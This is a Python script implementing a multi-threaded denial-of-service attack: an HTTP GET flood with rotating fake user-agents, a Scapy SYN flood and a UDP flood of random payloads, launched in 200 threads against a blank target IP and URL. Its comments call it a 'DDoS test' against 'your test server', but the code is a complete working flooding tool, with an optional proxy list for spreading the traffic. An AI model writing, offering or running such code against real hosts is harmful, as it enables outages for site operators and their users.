import threading
import requests
import time
import random
import socket
from scapy.all import *
from fake_useragent import UserAgent

# Configuration
TARGET_IP = ""  # Replace with your test server IP
TARGET_PORT = 80              # HTTP port (change for other services)
TARGET_URL = ""               # For HTTP flood
THREAD_COUNT = 200            # Number of threads
PROXY_LIST = []               # Optional: Add proxies for distributed testing

# Initialize fake user-agent
ua = UserAgent()

# HTTP Flood Attack
def http_flood():
    while True:
        try:
            headers = {
                'User-Agent': ua.random,
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
            }
            requests.get(TARGET_URL, headers=headers, timeout=1)
            print("[HTTP] Request sent")
        except:
            pass
        time.sleep(0.01)

# SYN Flood Emulation (using Scapy)
def syn_flood():
    while True:
        ip = IP(dst=TARGET_IP)
        tcp = TCP(sport=random.randint(1024, 65535), dport=TARGET_PORT, flags="S")
        send(ip/tcp, verbose=0)
        print("[SYN] Packet sent")

# UDP Flood Emulation
def udp_flood():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    while True:
        data = random._urandom(1024)  # Random payload
        sock.sendto(data, (TARGET_IP, TARGET_PORT))
        print("[UDP] Packet sent")

# Start Attacks
def main():
    print(f"Starting DDoS test against {TARGET_IP}")
    for _ in range(THREAD_COUNT):
        threading.Thread(target=http_flood).start()
        threading.Thread(target=syn_flood).start()
        threading.Thread(target=udp_flood).start()

if __name__ == "__main__":
    main()

